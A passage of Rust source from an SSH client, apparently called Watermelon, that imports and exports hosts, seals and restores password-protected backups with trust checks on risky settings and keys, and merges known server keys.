/// key was read from (`key_by_path` is keyed by [`crate::paths::same_file_key`]). With
/// several, the last one found wins.
fn link_identity_files(hosts: &mut [Host], key_by_path: &HashMap<String, Id>) {
    for h in hosts.iter_mut() {
        let found = h.notes.lines().rev().filter_map(|l| l.strip_prefix("IdentityFile: ")).find_map(|p| key_by_path.get(&crate::paths::same_file_key(p))).cloned();
        if let Some(id) = found {
            h.auth.key_id = Some(id);
        }
    }
}

/// Imports hosts from a file: Watermelon JSON export or CSV. The file may come from anyone,
/// so every record is checked and settings that run something on connect are turned off.
pub fn import_hosts_file(core: &Core, path: &str) -> Result<ImportReport> {
    let bytes = import::read_file_limited(Path::new(path), import::MAX_IMPORT_FILE)?;
    let text = String::from_utf8_lossy(&bytes);
    let json = text.trim_start_matches('\u{feff}').trim_start().starts_with('{');
    let (folders, hosts) = if json { import::import_hosts_json(&text)? } else { (vec![], import::hosts_from_csv(&text)?) };
    core.mutate(|d| {
        let mut report = ImportReport::default();
        // A hosts file can mark hosts archived itself: none of them is counted as ours.
        add_imported_hosts(d, folders, hosts, Vec::new(), true, &HashSet::new(), &mut report);
        Ok(report)
    })
}

/// JSON, or CSV when the file name ends in .csv. Written owner-only: it lists servers,
/// users and notes.
pub fn export_hosts_file(core: &Core, path: &str) -> Result<usize> {
    let lib = core.library()?;
    let csv = Path::new(path).extension().is_some_and(|e| e.eq_ignore_ascii_case("csv"));
    let text = if csv { import::export_hosts_csv(&lib) } else { import::export_hosts_json(&lib) };
    crate::paths::write_private(Path::new(path), text.as_bytes())?;
    Ok(lib.hosts.len())
}

async fn ask_backup_password(core: &Arc<Core>, confirm: bool, error: Option<Said>) -> Result<Zeroizing<String>> {
    let mut error = error;
    loop {
        let mut tr = Texts::new().with("title", if confirm { "core.backup.protect.title" } else { "core.backup.open.title" }, &[]).with("field.0", "core.field.backupPassword", &[]).said("error", error.as_ref());
        if confirm {
            tr = tr.with("field.1", "core.field.repeatPassword", &[]).with("instructions", "core.backup.protect.instructions", &[]);
        }
        let mut fields = vec![PromptField { label: "Backup password".into(), echo: false }];
        if confirm {
            fields.push(PromptField { label: "Repeat password".into(), echo: false });
        }
        let prompt = AuthPrompt {
            prompt_id: String::new(),
            kind: "backupPassword".into(),
            title: if confirm { "Protect the backup".into() } else { "Open the backup".into() },
            host: None,
            user: None,
            key_name: None,
            instructions: if confirm { "The backup contains your passwords and keys. You need this password to restore it.".into() } else { String::new() },
            fields,
            can_remember: false,
            error: error.as_ref().map(|e| e.text.clone()),
            server_message: None,
            tr,
        };
        let Some(ans) = core.prompts.ask_auth(core.sink.as_ref(), prompt).await else { return Err(Error::Cancelled) };
        let a = ans.answers.first().cloned().unwrap_or_default();
        if confirm && ans.answers.get(1).map(|b| **b != *a).unwrap_or(true) {
            error = Some(Said::new("core.backup.error.mismatch", &[], "The passwords don't match"));
            continue;
        }
        if confirm && a.chars().count() < 8 {
            error = Some(Said::new("core.backup.error.tooShort", &[], "Use at least 8 characters"));
            continue;
        }
        return Ok(a);
    }
}

pub async fn backup_export(core: &Arc<Core>, path: &str) -> Result<()> {
    let pw = ask_backup_password(core, true, None).await?;
    // Serialized under the read lock into one buffer that is wiped on drop (no clone of the
    // vault). Sync membership never serializes with the data, so it can't end up here.
    let plain = core.read(vault::backup_plaintext)??;
    let bytes = tokio::task::spawn_blocking(move || vault::seal_backup(&plain, &pw)).await.map_err(|e| Error::Other(e.to_string()))??;
    crate::paths::write_private(Path::new(path), &bytes)?;
    Ok(())
}

/// Restores a backup into this vault: adds what is missing, never overwrites. A backup can
/// come from someone else, so before anything is stored the user says whether it is their
/// own when it has settings that run on connect or server keys (see [`restore_into`]).
pub async fn backup_import(core: &Arc<Core>, path: &str) -> Result<ImportReport> {
    let file = PathBuf::from(path);
    let bytes = tokio::task::spawn_blocking(move || import::read_file_limited(&file, MAX_BACKUP_FILE)).await.map_err(|e| Error::Other(e.to_string()))??;
    // Shared by the password retries instead of copied for each.
    let bytes = Arc::new(bytes);
    let mut error: Option<Said> = None;
    let mut restored = None;
    for _ in 0..3 {
        let pw = ask_backup_password(core, false, error.take()).await?;
        let b = bytes.clone();
        match tokio::task::spawn_blocking(move || vault::import_backup(&b, &pw)).await.map_err(|e| Error::Other(e.to_string()))? {
            Ok(data) => {
                restored = Some(data);
                break;
            }
            Err(Error::WrongPassword) => error = Some(Said::new("core.backup.error.wrongPassword", &[], "Wrong password, try again")),
            Err(e) => return Err(e),
        }
    }
    drop(bytes);
    let Some(data) = restored else { return Err(Error::WrongPassword) };
    // Parsing key files is CPU work: off the async workers.
    let (data, mut report, proven) = tokio::task::spawn_blocking(move || {
        let mut data = data;
        let mut report = ImportReport::default();
        let proven = check_backup_keys(&mut data, &mut report);
        (data, report, proven)
    })
    .await
    .map_err(|e| Error::Other(e.to_string()))?;
    let risks = core.read(|d| backup_risks(d, &data, &proven))?;
    let trusted = !risks.is_empty() && ask_backup_trust(core, &risks).await;
    core.mutate(|d| {
        restore_into(d, data, trusted, &proven, &mut report);
        Ok(())
    })?;
    Ok(report)
}

/// What a backup holds that only its owner should bring in as it is: settings that run
/// something when a host connects, and server keys (which decide what server a host
/// really reaches).
#[derive(Debug, Default, PartialEq)]
struct BackupRisks {
    hosts: usize,
    tunnels: usize,
    host_keys: usize,
    /// Keys that stand for keys already here but can't prove it (see [`check_backup_keys`]).
    keys: usize,
}

impl BackupRisks {
    fn is_empty(&self) -> bool {
        *self == BackupRisks::default()
    }
}

/// Counts the risky parts of `data` that a restore into `d` would add. `proven`: the keys
/// whose material proved what it holds.
fn backup_risks(d: &VaultData, data: &VaultData, proven: &HashSet<Id>) -> BackupRisks {
    let hosts: HashSet<&str> = d.hosts.iter().map(|h| h.id.as_str()).collect();
    let ours = |k: &KeyRecord| d.keys.iter().any(|x| x.id == k.id || (!k.fingerprint.is_empty() && x.fingerprint == k.fingerprint));
    let tunnels: HashSet<&str> = d.tunnels.iter().map(|t| t.id.as_str()).collect();
    let known: HashSet<(String, u16)> = d.known_hosts.iter().map(|k| (k.host.to_lowercase(), k.port)).collect();
    BackupRisks {
        hosts: data.hosts.iter().filter(|h| !hosts.contains(h.id.as_str()) && !crate::validate::risky_settings(h).is_empty()).count(),
        tunnels: data.tunnels.iter().filter(|t| t.auto_start && !tunnels.contains(t.id.as_str())).count(),
        host_keys: data.known_hosts.iter().filter(|k| !known.contains(&(k.host.trim().to_lowercase(), k.port))).count(),
        keys: data.keys.iter().filter(|k| !proven.contains(&k.id) && ours(k)).count(),
    }
}

/// Asks in the secure window (the main window can't answer it) whether the backup is the
/// user's own. Leaving things out is the default, also when the prompt times out.
async fn ask_backup_trust(core: &Arc<Core>, risks: &BackupRisks) -> bool {
    let mut what = Vec::new();
    if risks.hosts > 0 {
        what.push(format!("{} with startup commands, agent forwarding or other settings that apply on connect", import::plural(risks.hosts, "host", "hosts")));
    }
    if risks.tunnels > 0 {
        what.push(format!("{} that start by themselves", import::plural(risks.tunnels, "tunnel", "tunnels")));
    }
    if risks.host_keys > 0 {
        what.push(format!("{} for servers this device doesn't trust yet", import::plural(risks.host_keys, "server key", "server keys")));
    }
    if risks.keys > 0 {
        what.push(format!("{} that match keys here but can't be checked (a passphrase hides their private half)", import::plural(risks.keys, "key", "keys")));
    }
    let prompt = crate::prompts::ChoicePrompt {
        prompt_id: String::new(),
        title: "Is this backup yours?".into(),
        message: format!(
            "It has {}. Keep them only if you made this backup. If you leave them out, those settings are turned off, you confirm each server's key when you first connect, and hosts that used those keys need theirs picked again.",
            what.join(", ")
        ),
        choices: vec![
            crate::prompts::Choice { id: "leave".into(), label: "Leave them out".into(), primary: true, danger: false },
            crate::prompts::Choice { id: "keep".into(), label: "Keep them".into(), primary: false, danger: true },
        ],
        default_choice: "leave".into(),
        secure: true,
        tr: Texts::new().with("title", "core.backup.yours.title", &[]).with("choice.leave", "core.backup.yours.leave", &[]).with("choice.keep", "core.backup.yours.keep", &[]),
    };
    core.prompts.ask_choice(core.sink.as_ref(), prompt).await == "keep"
}

/// Checks the keys of a backup before anything is stored: key files asking for
/// unreasonable KDF work are refused, and each record is rebuilt from its material, so it
/// can't claim to be another key (one of ours, say) than the one it holds.
///
/// Returns the keys whose material proves it holds the key its record names (see
/// [`proves_key`]): only those may stand for a key already here.
fn check_backup_keys(data: &mut VaultData, report: &mut ImportReport) -> HashSet<Id> {
    let mut proven = HashSet::new();
    for k in std::mem::take(&mut data.keys) {
        let name = crate::validate::line(&k.name, 60);
        let Some(pem) = data.key_material.get(&k.id) else {
            report.skipped.push(format!("Key {name}: the backup has no private key for it"));
            continue;
        };
        match keys::check_import_kdf(pem).and_then(|_| keys::rebuild_record(k, pem)) {
            Ok(mut rec) => {
                rec.name = crate::validate::line(&rec.name, 256);
                rec.comment = crate::validate::line(&rec.comment, 1024);
                if proves_key(pem, &rec.fingerprint) {
                    proven.insert(rec.id.clone());
                }
                data.keys.push(rec);
            }
            Err(e) => report.skipped.push(format!("Key {name}: {e}")),
        }
    }
    proven
}

/// Whether key material holds the private half of the key it names: an unencrypted key
/// signs a fresh challenge that its public key verifies. The public half of an encrypted
/// key (OpenSSH, PuTTY) comes from a clear header that nothing checks until the key is
/// decrypted, so a crafted backup could pair anyone's public key (from GitHub, say) with
/// junk: that proves nothing.
fn proves_key(pem: &str, fingerprint: &str) -> bool {
    use russh::keys::HashAlg;
    if keys::needs_passphrase(pem) {
        return false;
    }
    let Ok(key) = keys::decode(pem, None) else { return false };
    let public = key.public_key();
    if public.fingerprint(HashAlg::Sha256).to_string() != fingerprint {
        return false;
    }
    const NAMESPACE: &str = "watermelon-restore-check";
    let challenge = crate::crypto::random_bytes::<32>();
    key.sign(NAMESPACE, HashAlg::Sha512, &challenge).and_then(|sig| public.verify(NAMESPACE, &challenge, &sig)).is_ok()
}

/// Merges a decrypted backup into `d`: records already here (same id) are kept as they
/// are, and every new one is checked (`validate`). Unless `trusted` (the user said the
/// backup is theirs), settings that apply on connect are turned off, tunnels don't start by
/// themselves and server keys are left out. Even then, a server key is never added for a
/// server that already has a different one.
fn restore_into(d: &mut VaultData, data: VaultData, trusted: bool, proven: &HashSet<Id>, report: &mut ImportReport) {
    let before = RecordIds::of(d);
    restore_records(d, data, trusted, proven, report);
    before.restamp_new(d, now_ms());
}

/// The ids of the records of a vault, to tell afterwards which ones a restore added.
struct RecordIds {
    hosts: HashSet<Id>,
    folders: HashSet<Id>,
    identities: HashSet<Id>,
    keys: HashSet<Id>,
    snippets: HashSet<Id>,
    tunnels: HashSet<Id>,
    known_hosts: HashSet<(String, u16, String)>,
}

impl RecordIds {
    fn of(d: &VaultData) -> Self {
        let ids = |v: &mut dyn Iterator<Item = &Id>| v.cloned().collect::<HashSet<Id>>();
        RecordIds {
            hosts: ids(&mut d.hosts.iter().map(|x| &x.id)),
            folders: ids(&mut d.folders.iter().map(|x| &x.id)),
            identities: ids(&mut d.identities.iter().map(|x| &x.id)),
            keys: ids(&mut d.keys.iter().map(|x| &x.id)),
            snippets: ids(&mut d.snippets.iter().map(|x| &x.id)),
            tunnels: ids(&mut d.tunnels.iter().map(|x| &x.id)),
            known_hosts: d.known_hosts.iter().map(|k| (k.host.to_lowercase(), k.port, k.algorithm.clone())).collect(),
        }
    }

    /// Restoring is a deliberate act now: what it added gets a fresh stamp and loses any
    /// tombstone (as an undo does), so the next sync doesn't delete it again because it was
    /// deleted once, here or on another device, after the backup was made.
    fn restamp_new(&self, d: &mut VaultData, now: i64) {
        let mut revived: Vec<Id> = Vec::new();
        macro_rules! restamp {
            ($list:expr, $seen:expr) => {
                for x in $list.iter_mut().filter(|x| !$seen.contains(&x.id)) {
                    x.updated_at = now;
                    revived.push(x.id.clone());
                }
            };
        }
        restamp!(d.hosts, self.hosts);
        restamp!(d.folders, self.folders);
        restamp!(d.identities, self.identities);
        restamp!(d.keys, self.keys);
        restamp!(d.snippets, self.snippets);
        restamp!(d.tunnels, self.tunnels);
        for id in revived {
            d.tombstones.remove(&id);
        }
        for k in d.known_hosts.iter_mut().filter(|k| !self.known_hosts.contains(&(k.host.to_lowercase(), k.port, k.algorithm.clone()))) {
            k.added_at = now;
            d.tombstones.remove(&crate::sync::known_host_tombstone_id(&k.host, k.port));
        }
    }
}

fn restore_records(d: &mut VaultData, data: VaultData, trusted: bool, proven: &HashSet<Id>, report: &mut ImportReport) {
    let VaultData { hosts, folders, identities, keys, mut key_material, known_hosts, snippets, tunnels, secrets, secret_bindings, .. } = data;
    // Keys (already checked): one already here (same id, or same fingerprint under another
    // id) is not added again, and what pointed at the backup's copy points at ours, but
    // only when the backup's material proved it holds that key, or the backup is the user's
    // own. Otherwise the backup's hosts, which may point at its own servers, would sign in
    // with our real key.
    let mut key_ids: HashMap<Id, Id> = HashMap::new();
    let mut added_keys: HashSet<Id> = HashSet::new();
    for k in keys {
        if let Some(x) = d.keys.iter().find(|x| x.id == k.id || (!k.fingerprint.is_empty() && x.fingerprint == k.fingerprint)) {
            if x.fingerprint == k.fingerprint && (trusted || proven.contains(&k.id)) {
                key_ids.insert(k.id.clone(), x.id.clone());
            }
            continue;
        }
        let Some(pem) = key_material.remove(&k.id) else { continue };
        if !crate::validate::is_id(&k.id) {
            continue;
        }
        d.key_material.insert(k.id.clone(), pem);
        added_keys.insert(k.id.clone());
        d.keys.push(k);
        report.keys_added += 1;
    }
    // A reference keeps a key this restore added or one matched above. Any other is
    // dropped, unless the backup is the user's own. True when one was dropped.
    let remap = |k: &mut Option<Id>| -> bool {
        let Some(id) = k.take() else { return false };
        *k = key_ids.get(&id).cloned().or_else(|| (trusted || added_keys.contains(&id)).then_some(id));
        k.is_none()
    };
    let mut unlinked = 0;

    let mut new_folders: HashSet<Id> = HashSet::new();
    for mut f in folders {
        if d.folders.iter().any(|x| x.id == f.id) {
            continue;
        }
        let name = crate::validate::line(&f.name, 60);
        match crate::validate::folder(&mut f) {
            Ok(()) if !f.id.is_empty() => {
                new_folders.insert(f.id.clone());
                d.folders.push(f);
            }
            Ok(()) => report.skipped.push(format!("Folder {name}: no id")),
            Err(e) => report.skipped.push(format!("Folder {name}: {e}")),
        }
    }
    import::break_folder_cycles(&mut d.folders);

    // Owners ("host:<id>", "identity:<id>") of the records this restore added.
    let mut new_owners: HashSet<String> = HashSet::new();
    for mut i in identities {
        if i.id.is_empty() || d.identities.iter().any(|x| x.id == i.id) {
            continue;
        }
        let dropped = remap(&mut i.key_id);
        let name = crate::validate::line(&i.name, 60);
        match crate::validate::identity(&mut i) {
            Ok(()) => {
                unlinked += usize::from(dropped);
                new_owners.insert(format!("identity:{}", i.id));
                d.identities.push(i);
            }
            Err(e) => report.skipped.push(format!("Identity {name}: {e}")),
        }
    }

    let mut new_hosts: HashSet<Id> = HashSet::new();
    let mut reset = 0;
    for mut h in hosts {
        if h.id.is_empty() || d.hosts.iter().any(|x| x.id == h.id) {
            continue;
        }
        let name = host_name(&h);
        let dropped = remap(&mut h.auth.key_id);
        if let Err(e) = crate::validate::host(&mut h) {
            report.skipped.push(format!("{name}: {e}"));
            continue;
        }
        unlinked += usize::from(dropped);
        if !trusted && crate::validate::reset_risky(&mut h) {
            reset += 1;
        }
        if h.folder_id.as_ref().is_some_and(|f| !d.folders.iter().any(|x| &x.id == f)) {
            h.folder_id = None;
        }
        new_owners.insert(format!("host:{}", h.id));
        new_hosts.insert(h.id.clone());
        d.hosts.push(h);
        report.hosts_added += 1;
    }
    let archived = settle_jumps(d, &new_hosts, &new_folders, report);
    if !archived.is_empty() {
        report.notes.push(archived_note(archived.len()));
    }
    if unlinked > 0 {
        report.notes.push(format!(
            "{} no longer sign in with a key: the backup couldn't show it holds the key they named. Pick the key again in each.",
            import::plural(unlinked, "host or identity", "hosts or identities")
        ));
    }

    for mut s in snippets {
        if s.id.is_empty() || d.snippets.iter().any(|x| x.id == s.id) {
            continue;
        }
        let name = crate::validate::line(&s.name, 60);
        match crate::validate::snippet(&mut s) {
            Ok(()) => d.snippets.push(s),
            Err(e) => report.skipped.push(format!("Snippet {name}: {e}")),
        }
    }

    let mut stopped = 0;
    for mut t in tunnels {
        if t.id.is_empty() || d.tunnels.iter().any(|x| x.id == t.id) || !d.hosts.iter().any(|h| h.id == t.host_id) {
            continue;
        }
        if !trusted && t.auto_start {
            t.auto_start = false;
            stopped += 1;
        }
        let name = crate::validate::line(&t.name, 60);
        match crate::validate::tunnel(&mut t) {
            Ok(()) => d.tunnels.push(t),
            Err(e) => report.skipped.push(format!("Tunnel {name}: {e}")),
        }
    }

    if trusted {
        add_host_keys(d, known_hosts, "backup", report);
    } else if !known_hosts.is_empty() {
        report.notes.push(format!("{} left out: you confirm each server's key when you first connect.", import::plural(known_hosts.len(), "server key", "server keys")));
    }

    // Saved passwords: for the records this restore added, and, from the user's own backup,
    // also for records here that have none. Never for anything that doesn't exist here.
    let exists = |d: &VaultData, owner: &str| match owner.split_once(':') {
        Some(("host", id)) => d.hosts.iter().any(|h| h.id == id),
        Some(("identity", id)) => d.identities.iter().any(|i| i.id == id),
        _ => false,
    };
    for (owner, secret) in secrets {
        if d.secrets.contains_key(&owner) || !(new_owners.contains(&owner) || (trusted && exists(d, &owner))) {
            continue;
        }
        // Bindings only narrow where a password may go, so they can come along.
        if let Some(b) = secret_bindings.get(&owner) {
            d.secret_bindings.entry(owner.clone()).or_insert_with(|| b.clone());
        }
        // Restoring is a deliberate act now: stamp it now, so an older "forget password"
        // tombstone from another device doesn't delete it again at the next sync.
        d.secrets.insert(owner, Secret::new(secret.as_str()));
    }

    if reset > 0 {
        report.notes.push(format!("{}: on-connect settings (startup command, environment variables, agent forwarding, legacy algorithms, shell integration) turned off.", import::plural(reset, "host", "hosts")));
    }
    if stopped > 0 {
        report.notes.push(format!("{} no longer start by themselves.", import::plural(stopped, "tunnel", "tunnels")));
    }
}

/// How a host is named in a report line.
fn host_name(h: &Host) -> String {
    let name = crate::validate::line(if h.label.trim().is_empty() { &h.address } else { &h.label }, 60);
    if name.is_empty() { "A host".into() } else { name }
}

/// Adds hosts read from a file or another app (with fresh ids) after checking each one;
/// rejected ones are listed in the report. With `reset_risky` (a file that may come from
/// anyone), settings that apply on connect are turned off. Imported tunnels never start by
/// themselves.
fn add_imported_hosts(d: &mut VaultData, folders: Vec<Folder>, hosts: Vec<Host>, tunnels: Vec<Tunnel>, reset_risky: bool, archived_by_import: &HashSet<Id>, report: &mut ImportReport) {
    let now = now_ms();
    // Lookups by id: a file can hold thousands of records, and this runs inside a vault write.
    let mut folder_ids: HashSet<Id> = d.folders.iter().map(|f| f.id.clone()).collect();
    let mut host_ids: HashSet<Id> = d.hosts.iter().map(|h| h.id.clone()).collect();
    let mut tunnel_ids: HashSet<Id> = d.tunnels.iter().map(|t| t.id.clone()).collect();
    let mut new_folders: HashSet<Id> = HashSet::new();
    for mut f in folders {
        if folder_ids.contains(&f.id) {
            continue;
        }
        let name = crate::validate::line(&f.name, 60);
        if let Err(e) = crate::validate::folder(&mut f) {
            report.skipped.push(format!("Folder {name}: {e}"));
            continue;
        }
        if f.id.is_empty() {
            f.id = new_id();
        }
        f.updated_at = now;
        folder_ids.insert(f.id.clone());
        new_folders.insert(f.id.clone());
        d.folders.push(f);
    }
    let mut new_hosts: HashSet<Id> = HashSet::new();
    // Hosts this import archived (not ones that were archived in the file already).
    let mut archived: HashSet<Id> = HashSet::new();
    let mut reset = 0;
    for mut h in hosts {
        let name = host_name(&h);
        if let Err(e) = crate::validate::host(&mut h) {
            report.skipped.push(format!("{name}: {e}"));
            continue;
        }
        let ours = archived_by_import.contains(&h.id);
        if h.id.is_empty() || host_ids.contains(&h.id) {
            h.id = new_id();
        }
        if h.folder_id.as_ref().is_some_and(|f| !folder_ids.contains(f)) {
            h.folder_id = None;
        }
        if reset_risky && crate::validate::reset_risky(&mut h) {
            reset += 1;
        }
        h.created_at = now;
        h.updated_at = now;
        h.last_used = None;
        if ours {
            archived.insert(h.id.clone());
        }
        host_ids.insert(h.id.clone());
        new_hosts.insert(h.id.clone());
        d.hosts.push(h);
        report.hosts_added += 1;
    }
    archived.extend(settle_jumps(d, &new_hosts, &new_folders, report));
    for mut t in tunnels {
        t.auto_start = false;
        if !host_ids.contains(&t.host_id) {
            continue;
        }
        let name = crate::validate::line(&t.name, 60);
        if let Err(e) = crate::validate::tunnel(&mut t) {
            report.skipped.push(format!("Tunnel {name}: {e}"));
            continue;
        }
        if t.id.is_empty() || tunnel_ids.contains(&t.id) {
            t.id = new_id();
        }
        t.updated_at = now;
        tunnel_ids.insert(t.id.clone());
        d.tunnels.push(t);
    }
    if reset > 0 {
        report.notes.push(format!(
            "{}: startup commands, environment variables, agent forwarding, legacy algorithms and shell integration were turned off. Turn them back on in a host if you trust the file.",
            import::plural(reset, "host", "hosts")
        ));
    }
    if !archived.is_empty() {
        report.notes.push(archived_note(archived.len()));
    }
}

fn archived_note(n: usize) -> String {
    format!("{} archived: they reach the server through a proxy or jump host that wasn't imported, or their jump hosts made a loop. Their notes say what to set up.", import::plural(n, "host", "hosts"))
}

/// Keeps newly added hosts from connecting directly when their original went through a jump
/// host, and from looping. Returns the hosts it archived.
///
/// - A new host whose own chain names a host that doesn't exist here loses the chain and is
///   archived. So is one that inherits such a chain from a new folder, whose default is then
///   cleared.
/// - Every jump loop with a new host in it is broken in one pass: each new host in it loses
///   its own chain or, when the chain is inherited, leaves its folder. Taking hops away
///   can't make a new loop, so one pass is enough (and it stays linear: a crafted file can
///   hold thousands of loops).
fn settle_jumps(d: &mut VaultData, new_hosts: &HashSet<Id>, new_folders: &HashSet<Id>, report: &mut ImportReport) -> HashSet<Id> {
    let mut archived: HashSet<Id> = HashSet::new();
    let ids: HashSet<Id> = d.hosts.iter().map(|h| h.id.clone()).collect();
    let broken: HashSet<Id> = d
        .folders
        .iter()
        .filter(|f| new_folders.contains(&f.id) && f.defaults.jump_chain.as_ref().is_some_and(|c| c.iter().any(|j| !ids.contains(j))))
        .map(|f| f.id.clone())
        .collect();
    let inherits_broken: HashSet<Id> = if broken.is_empty() {
        HashSet::new()
    } else {
        let folders = crate::core::folder_index(d);
        d.hosts
            .iter()
            .filter(|h| new_hosts.contains(&h.id) && h.jump_chain.is_empty())
            .filter(|h| crate::core::inherited_jump_folder(h, |id| folders.get(id).copied()).is_some_and(|f| broken.contains(&f.id)))
            .map(|h| h.id.clone())
            .collect()
    };
    for h in d.hosts.iter_mut().filter(|h| new_hosts.contains(&h.id)) {
        let why = if h.jump_chain.iter().any(|j| !ids.contains(j)) {
            h.jump_chain.clear();
            "one of its jump hosts wasn't imported"
        } else if inherits_broken.contains(&h.id) {
            "its folder's jump host wasn't imported"
        } else {
            continue;
        };
        if import::archive_unroutable(h, why) {
            archived.insert(h.id.clone());
        }
    }
    for f in d.folders.iter_mut().filter(|f| broken.contains(&f.id)) {
        f.defaults.jump_chain = None;
    }

    let mut looping: HashSet<Id> = HashSet::new();
    let mut old_loops = 0;
    for cycle in crate::core::jump_loops(d) {
        let before = looping.len();
        looping.extend(cycle.into_iter().filter(|id| new_hosts.contains(id)));
        if looping.len() == before {
            old_loops += 1;
        }
    }
    for h in d.hosts.iter_mut().filter(|h| looping.contains(&h.id)) {
        let why = if h.jump_chain.is_empty() {
            // The loop runs through its folder's default: leaving the folder breaks it
            // without changing the other hosts in there.
            h.folder_id = None;
            "its folder's jump hosts made a loop, so it was taken out of the folder"
        } else {
            h.jump_chain.clear();
            "its jump hosts made a loop"
        };
        if import::archive_unroutable(h, why) {
            archived.insert(h.id.clone());
        }
    }
    if old_loops > 0 {
        // Connecting through a loop that was already here fails cleanly; it is not ours to change.
        report.notes.push(format!("{} that {} already here {} still there.", import::plural(old_loops, "jump host loop", "jump host loops"), if old_loops == 1 { "was" } else { "were" }, if old_loops == 1 { "is" } else { "are" }));
    }
    archived
}

/// Adds server keys without ever replacing trust silently. A key is only added for a
/// server (host and port) that has no key here yet: a server that changed its key gets the
/// "changed" prompt on connect, not a new key from a file. The fingerprint and algorithm
/// are worked out from the key itself (a mismatching entry is dropped), and the entry says
/// where it came from.
fn add_host_keys(d: &mut VaultData, entries: Vec<KnownHost>, source: &str, report: &mut ImportReport) {
    if entries.is_empty() {
        return;
    }
    let trusted_before: HashSet<(String, u16)> = d.known_hosts.iter().map(|k| (k.host.to_lowercase(), k.port)).collect();
    let (mut conflicts, mut bad) = (0, 0);
    for k in entries {
        let host = k.host.trim().to_string();
        let parsed = russh::keys::parse_public_key_base64(k.public_key.trim()).ok().and_then(|pk| {
            let line = pk.to_openssh().ok()?;
            let mut it = line.split_whitespace();
            let (alg, b64) = (it.next()?.to_string(), it.next()?.to_string());
            Some((alg, b64, pk.fingerprint(russh::keys::HashAlg::Sha256).to_string()))
        });
        let Some((algorithm, public_key, fingerprint)) = parsed else {
            bad += 1;
            continue;
        };
        if k.port == 0 || crate::validate::check_address(&host, "The host").is_err() || (!k.fingerprint.is_empty() && k.fingerprint != fingerprint) {
            bad += 1;
            continue;
        }
        if d.known_hosts.iter().any(|x| x.host.eq_ignore_ascii_case(&host) && x.port == k.port && x.fingerprint == fingerprint) {
            continue;
        }
        if trusted_before.contains(&(host.to_lowercase(), k.port)) {
            conflicts += 1;
            continue;
        }
        let added_at = if k.added_at > 0 { k.added_at } else { now_ms() };
        d.known_hosts.push(KnownHost { host, port: k.port, algorithm, fingerprint, public_key, added_at, source: source.to_string() });
        report.known_hosts_added += 1;
    }
    if conflicts > 0 {
        report.skipped.push(format!("{}: those servers already have another trusted key here", import::plural(conflicts, "server key", "server keys")));
    }
    if bad > 0 {
        report.skipped.push(format!("{}: unreadable, or the fingerprint doesn't match the key", import::plural(bad, "server key", "server keys")));
    }
}

pub fn emit_library(core: &Core) {
    core.emit(Event::LibraryChanged);
}

// ------------------------------------------------------------------ open with a local app

/// Largest file "Open with local app" copies.
const OPEN_LOCAL_MAX: u64 = 200 * 1024 * 1024;

/// What "Open with local app" did.
#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct OpenLocal {
    /// The private local copy to hand to the desktop. None when refused (no copy is kept).
    pub path: Option<String>,
    /// The file's type as the desktop sees it.
    pub mime: String,
    /// Why it wasn't opened (see [`crate::openwith`]); the UI offers a download instead.
    pub refused: Option<String>,
}

/// Where the copies made for "Open with local app" live, one private folder each.
fn open_copies_dir(paths: &crate::paths::Paths) -> PathBuf {
    paths.private_tmp().join("open")
}

/// The folders of copies whose watcher still runs. A lock keeps those: the user may be
/// editing one in another app (auto-lock and screen lock come often), and saves keep
/// being uploaded until the watcher ends (after 4 hours, when the file is gone, or on a
/// conflict).
static WATCHED: std::sync::Mutex<Vec<PathBuf>> = std::sync::Mutex::new(Vec::new());

/// Marks a copy's folder as watched while it lives (also if the watcher task panics).
struct Watching(PathBuf);

impl Watching {
    fn new(dir: PathBuf) -> Self {
        WATCHED.lock().unwrap_or_else(std::sync::PoisonError::into_inner).push(dir.clone());
        Watching(dir)
    }
}

impl Drop for Watching {
    fn drop(&mut self) {
        WATCHED.lock().unwrap_or_else(std::sync::PoisonError::into_inner).retain(|d| d != &self.0);
    }
}

/// In each copy's folder: the copy's modification time when it last matched the server
/// (just downloaded, or uploaded), and its name. A copy's name never has a `:` in it
/// (`is_safe_component`), so this can't be the copy. Windows refuses `:` in any name, so
/// there the record has a plain name, which `edit_locally` refuses for server files.
#[cfg(not(windows))]
const SYNCED: &str = ":synced";
#[cfg(windows)]
const SYNCED: &str = ".watermelon-synced";

fn nanos(t: std::time::SystemTime) -> u128 {
    t.duration_since(std::time::UNIX_EPOCH).map(|d| d.as_nanos()).unwrap_or(0)
}

/// Records that the copy, as modified at `mtime`, has nothing the server lacks.
fn mark_synced(dir: &Path, name: &str, mtime: std::time::SystemTime) -> std::io::Result<()> {
    crate::paths::write_private(&dir.join(SYNCED), format!("{}\n{name}\n", nanos(mtime)).as_bytes())
}

fn read_synced(dir: &Path) -> Option<(u128, String)> {
    let text = String::from_utf8(read_local_bounded(&dir.join(SYNCED), 4096)?).ok()?;
    let mut lines = text.lines();
    Some((lines.next()?.parse().ok()?, lines.next()?.to_string()))
}

fn modified(p: &Path) -> Option<std::time::SystemTime> {
    std::fs::symlink_metadata(p).and_then(|m| m.modified()).ok()
}

/// The files in a copy's folder that may hold edits the server doesn't have. When in
/// doubt a file counts: the copy itself unless the record says it is unchanged since it
/// last matched the server (no record: a crash right after the download, or an older
/// version), and any other file (a "Save as" next to it, an editor's backup).
fn unsaved_files(dir: &Path) -> std::io::Result<Vec<PathBuf>> {
    let synced = read_synced(dir);
    let mut out = Vec::new();
    for e in std::fs::read_dir(dir)? {
        let e = e?;
        let name = e.file_name();
        if name == SYNCED || !e.file_type()?.is_file() {
            continue;
        }
        let clean = synced.as_ref().is_some_and(|(t, n)| name.to_str() == Some(n.as_str()) && modified(&e.path()).map(nanos) == Some(*t));
        if !clean {
            out.push(e.path());
        }
    }
    Ok(out)
}

/// Where edits that never reached the server are kept: a folder the user can find (in
/// Downloads), owner-only. In portable mode (WATERMELON_HOME) and tests, inside the
/// data folder instead.
fn recovery_dir(paths: &crate::paths::Paths) -> std::io::Result<PathBuf> {
    let base = if cfg!(test) || std::env::var_os("WATERMELON_HOME").is_some() {
        paths.data_dir.clone()
    } else {
        directories::UserDirs::new().and_then(|u| u.download_dir().map(Path::to_path_buf)).unwrap_or_else(crate::paths::home_dir)
    };
    let dir = base.join("Watermelon recovered edits");
    std::fs::create_dir_all(&dir)?;
    crate::paths::restrict_dir(&dir)?;
    Ok(dir)
}

/// Copies (or moves) `file` into the recovery folder under a free name ("x (2).pdf").
fn keep_aside(paths: &crate::paths::Paths, file: &Path, move_it: bool) -> std::io::Result<PathBuf> {
    let to = recovery_dir(paths)?;
